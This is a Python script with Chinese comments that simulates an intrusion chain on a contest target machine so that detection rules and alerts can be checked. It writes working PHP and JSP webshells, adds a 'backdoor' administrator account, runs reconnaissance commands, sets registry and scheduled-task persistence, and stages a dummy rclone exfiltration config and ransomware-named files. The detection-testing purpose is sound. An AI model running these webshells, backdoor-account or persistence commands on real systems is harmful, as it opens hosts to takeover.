#!/usr/bin/env python3
"""
Solar月赛靶机 - 攻击复现脚本
用于验证威胁检测规则的有效性

使用方式：
  1. 在收集端启动Kellect采集（持续10分钟）：
     kellet.exe -e 0xef -s 192.168.179.1:9999
  
  2. 在靶机上执行此脚本：
     python attack_simulation.py
     
  3. 等待采集完成，检查是否生成正确的告警
"""

import subprocess
import time
import os
import sys
from pathlib import Path
from datetime import datetime

class AttackSimulator:
    def __init__(self):
        self.log = []
        self.test_results = {}
        self.start_time = datetime.now()
        
    def log_action(self, stage, action, expected_detection):
        """记录测试步骤"""
        msg = f"[{stage}] {action} | 期望检测: {expected_detection}"
        print(msg)
        self.log.append(msg)
        
    def wait_for_logging(self, seconds=2):
        """等待ETW日志写入"""
        time.sleep(seconds)
        
    def run_cmd(self, cmd, description=""):
        """执行命令并等待日志"""
        print(f"\n🔄 执行: {description}")
        print(f"   命令: {cmd}")
        try:
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
            print(f"   ✅ 完成 (返回码: {result.returncode})")
            if result.stdout:
                print(f"   输出: {result.stdout[:200]}")
            self.wait_for_logging()
            return True
        except Exception as e:
            print(f"   ❌ 错误: {e}")
            return False
    
    # ============================================================
    # 第1阶段：WebShell创建（模拟SQL注入结果）
    # ============================================================
    def stage1_webshell_creation(self):
        print("\n" + "="*70)
        print("【阶段1】WebShell创建（SQL注入后的结果）")
        print("="*70)
        
        # 创建WebRoot目录
        print("✓ 创建Web目录...")
        webroot = Path("C:\\inetpub\\wwwroot")
        webroot.mkdir(parents=True, exist_ok=True)
        
        # 创建PHP WebShell
        self.log_action("1-WebShell", "创建PHP文件", "FT7 (Webshell上传)")
        shell_path = webroot / "shell.php"
        shell_code = '<?php system($_GET["cmd"]); ?>'
        
        try:
            with open(shell_path, 'w') as f:
                f.write(shell_code)
            print(f"  ✅ 创建: {shell_path}")
            self.test_results['webshell_creation'] = True
        except Exception as e:
            print(f"  ❌ 失败: {e}")
            self.test_results['webshell_creation'] = False
        
        self.wait_for_logging(3)
        
        # 创建其他格式的WebShell
        for ext, code in [
            (".aspx", "@Page Language=\"C#\" %>\n<%@ System.Diagnostics; %>"),
            (".jsp", "<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>"),
        ]:
            shell_file = webroot / f"shell{ext}"
            try:
                with open(shell_file, 'w') as f:
                    f.write(code)
                print(f"  ✅ 创建: {shell_file}")
            except Exception as e:
                print(f"  ❌ 失败: {e}")
        
        self.wait_for_logging()
    
    # ============================================================
    # 第2阶段：后门账户创建
    # ============================================================
    def stage2_backdoor_account(self):
        print("\n" + "="*70)
        print("【阶段2】后门账户创建")
        print("="*70)
        
        # 创建后门用户
        self.log_action("2-账户", "创建后门账户", "PT10 + PS1 (命令执行 + 持久化)")
        
        cmd1 = 'net user backdoor P@ssw0rd123 /add'
        self.run_cmd(cmd1, "添加后门用户")
        
        cmd2 = 'net localgroup administrators backdoor /add'
        self.run_cmd(cmd2, "添加到管理员组")
        
        # 查看用户列表（会生成信息收集告警）
        self.log_action("2-信息收集", "查询用户列表", "PS4")
        self.run_cmd('net user', "列出所有用户")
        self.run_cmd('net group', "列出所有组")
        
        self.test_results['backdoor_account'] = True
    
    # ============================================================
    # 第3阶段：系统信息收集
    # ============================================================
    def stage3_recon(self):
        print("\n" + "="*70)
        print("【阶段3】系统侦察活动")
        print("="*70)
        
        recon_commands = [
            ('ipconfig /all', "网络配置获取"),
            ('systeminfo', "系统信息"),
            ('tasklist', "进程列表"),
            ('tasklist /v', "详细进程信息"),
            ('netstat -ano', "网络连接"),
            ('wmic os get name', "操作系统版本"),
            ('whoami', "当前用户"),
            ('hostname', "计算机名"),
            ('dir C:\\', "目录列表"),
        ]
        
        for cmd, desc in recon_commands:
            self.log_action("3-侦察", cmd, "PT10 + PS4")
            self.run_cmd(cmd, desc)
        
        self.test_results['recon'] = True
    
    # ============================================================
    # 第4阶段：Registry持久化
    # ============================================================
    def stage4_persistence(self):
        print("\n" + "="*70)
        print("【阶段4】Registry持久化")
        print("="*70)
        
        persistence_commands = [
            # Run键持久化
            (r'reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "SystemUpdate" /t REG_SZ /d "C:\\malware.exe"',
             "Run键持久化"),
            
            # RunOnce键
            (r'reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce" /v "Install" /t REG_SZ /d "cmd /c whoami"',
             "RunOnce键持久化"),
            
            # Winlogon持久化
            (r'reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" /v "Userinit" /t REG_SZ /d "C:\\Windows\\System32\\userinit.exe,C:\\backdoor.exe"',
             "Winlogon持久化"),
            
            # 查看Registry
            (r'reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run"',
             "查看Run键"),
        ]
        
        for cmd, desc in persistence_commands:
            self.log_action("4-持久化", desc, "PS1 (持久化)")
            self.run_cmd(cmd, desc)
        
        self.test_results['persistence'] = True
    
    # ============================================================
    # 第5阶段：计划任务创建
    # ============================================================
    def stage5_scheduled_task(self):
        print("\n" + "="*70)
        print("【阶段5】计划任务创建")
        print("="*70)
        
        task_commands = [
            # 创建计划任务
            ('schtasks /create /tn "SystemSync" /tr "cmd /c whoami > C:\\Temp\\log.txt" /sc daily /st 00:00 /f',
             "创建计划任务"),
            
            # 运行计划任务
            ('schtasks /run /tn "SystemSync"',
             "运行计划任务"),
            
            # 查看计划任务
            ('schtasks /query /v',
             "列出计划任务"),
        ]
        
        for cmd, desc in task_commands:
            self.log_action("5-计划任务", desc, "PS1 + PT10")
            self.run_cmd(cmd, desc)
        
        self.test_results['scheduled_task'] = True
    
    # ============================================================
    # 第6阶段：数据外泄工具
    # ============================================================
    def stage6_data_exfil(self):
        print("\n" + "="*70)
        print("【阶段6】数据外泄工具（模拟）")
        print("="*70)
        
        # 创建Rclone目录和配置
        rclone_dir = Path("C:\\Users\\Administrator\\Downloads\\rclone")
        rclone_dir.mkdir(parents=True, exist_ok=True)
        
        # 模拟rclone.conf
        self.log_action("6-外泄", "创建Rclone配置", "PS5 (数据外泄)")
        rclone_conf = rclone_dir / "rclone.conf"
        config_content = """
[s3_bucket]
type = s3
provider = AWS
access_key_id = AKIAIOSFODNN7EXAMPLE
secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY
region = us-east-1
"""
        try:
            with open(rclone_conf, 'w') as f:
                f.write(config_content)
            print(f"  ✅ 创建Rclone配置: {rclone_conf}")
        except Exception as e:
            print(f"  ❌ 失败: {e}")
        
        # 创建假的rclone.exe
        rclone_exe = rclone_dir / "rclone.exe"
        try:
            with open(rclone_exe, 'wb') as f:
                f.write(b"MZ")  # PE header
            print(f"  ✅ 创建Rclone可执行文件: {rclone_exe}")
        except Exception as e:
            print(f"  ❌ 失败: {e}")
        
        self.wait_for_logging()
        self.test_results['data_exfil'] = True
    
    # ============================================================
    # 第7阶段：勒索软件特征
    # ============================================================
    def stage7_ransomware(self):
        print("\n" + "="*70)
        print("【阶段7】勒索软件加密特征")
        print("="*70)
        
        # 创建测试文件并赋予.f910ba后缀
        test_dir = Path("C:\\Users\\Public\\Documents")
        test_dir.mkdir(parents=True, exist_ok=True)
        
        self.log_action("7-加密", "创建加密文件", "PS5 + PS2")
        
        test_files = [
            "important.f910ba",
            "database.f910ba",
            "backup.f910ba",
        ]
        
        for filename in test_files:
            filepath = test_dir / filename
            try:
                with open(filepath, 'w') as f:
                    f.write("encrypted data")
                print(f"  ✅ 创建: {filepath}")
                self.wait_for_logging(1)  # 每个文件等待一下
            except Exception as e:
                print(f"  ❌ 失败: {e}")
        
        self.test_results['ransomware'] = True
    
    # ============================================================
    # 第8阶段：Webshell命令执行
    # ============================================================
    def stage8_webshell_execution(self):
        print("\n" + "="*70)
        print("【阶段8】Webshell通过Web服务启动cmd")
        print("="*70)
        
        # 模拟w3wp.exe (IIS worker process) 执行cmd命令
        self.log_action("8-Webshell", "w3wp启动cmd", "PT9 + FT7")
        
        # 这需要IIS支持，如果没有IIS，手动创建事件
        print("  💡 需要IIS且该服务运行。如果无IIS，将跳过此步骤")
        
        try:
            # 尝试查询IIS进程
            result = subprocess.run('tasklist | find "w3wp"', shell=True, capture_output=True, text=True)
            if "w3wp" in result.stdout:
                print("  ✅ IIS运行中，WebShell命令执行会被记录")
                self.test_results['webshell_execution'] = True
            else:
                print("  ℹ️ IIS未运行，跳过此测试")
        except:
            print("  ℹ️ IIS检查失败，跳过此测试")
    
    # ============================================================
    # 生成报告
    # ============================================================
    def generate_report(self):
        print("\n" + "="*70)
        print("【测试完成】生成报告")
        print("="*70)
        
        elapsed = (datetime.now() - self.start_time).total_seconds()
        
        print(f"\n测试用时: {elapsed:.1f} 秒")
        print(f"\n✅ 成功执行的阶段:")
        for stage, result in self.test_results.items():
            status = "✅" if result else "❌"
            print(f"  {status} {stage}")
        
        print(f"\n📝 后续步骤:")
        print("  1. 等待Kellect采集完成（共10分钟）")
        print("  2. 在Django后端查询告警数量: /api/alerts/")
        print("  3. 检查是否生成以下告警:")
        print("     - FT7: Webshell上传")
        print("     - PT9: Webshell命令执行")
        print("     - PT10: 命令执行")
        print("     - PS1: 持久化")
        print("     - PS4: 信息收集")
        print("     - PS5: 数据外泄")
        print("     - PS2: 权限操纵")
        print("  4. 检查LLM分析是否准确识别各个阶段")
        
        # 保存日志
        log_file = Path("attack_simulation.log")
        with open(log_file, 'w', encoding='utf-8') as f:
            f.write("\n".join(self.log))
        print(f"\n📄 详细日志保存到: {log_file}")
    
    def run_all(self):
        """执行所有测试阶段"""
        print("\n" + "#"*70)
        print("# Solar月赛 - 完整攻击模拟")
        print(f"# 开始时间: {self.start_time}")
        print("#"*70)
        
        try:
            self.stage1_webshell_creation()
            self.stage2_backdoor_account()
            self.stage3_recon()
            self.stage4_persistence()
            self.stage5_scheduled_task()
            self.stage6_data_exfil()
            self.stage7_ransomware()
            self.stage8_webshell_execution()
        except KeyboardInterrupt:
            print("\n⚠️ 测试被中断")
        except Exception as e:
            print(f"\n❌ 意外错误: {e}")
        finally:
            self.generate_report()

if __name__ == "__main__":
    # 检查管理员权限
    import ctypes
    try:
        is_admin = ctypes.windll.shell32.IsUserAnAdmin()
    except:
        is_admin = False
    
    if not is_admin:
        print("⚠️ 请以管理员身份运行此脚本！")
        print("在PowerShell中执行: Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope Process; python attack_simulation.py")
        sys.exit(1)
    
    simulator = AttackSimulator()
    simulator.run_all()
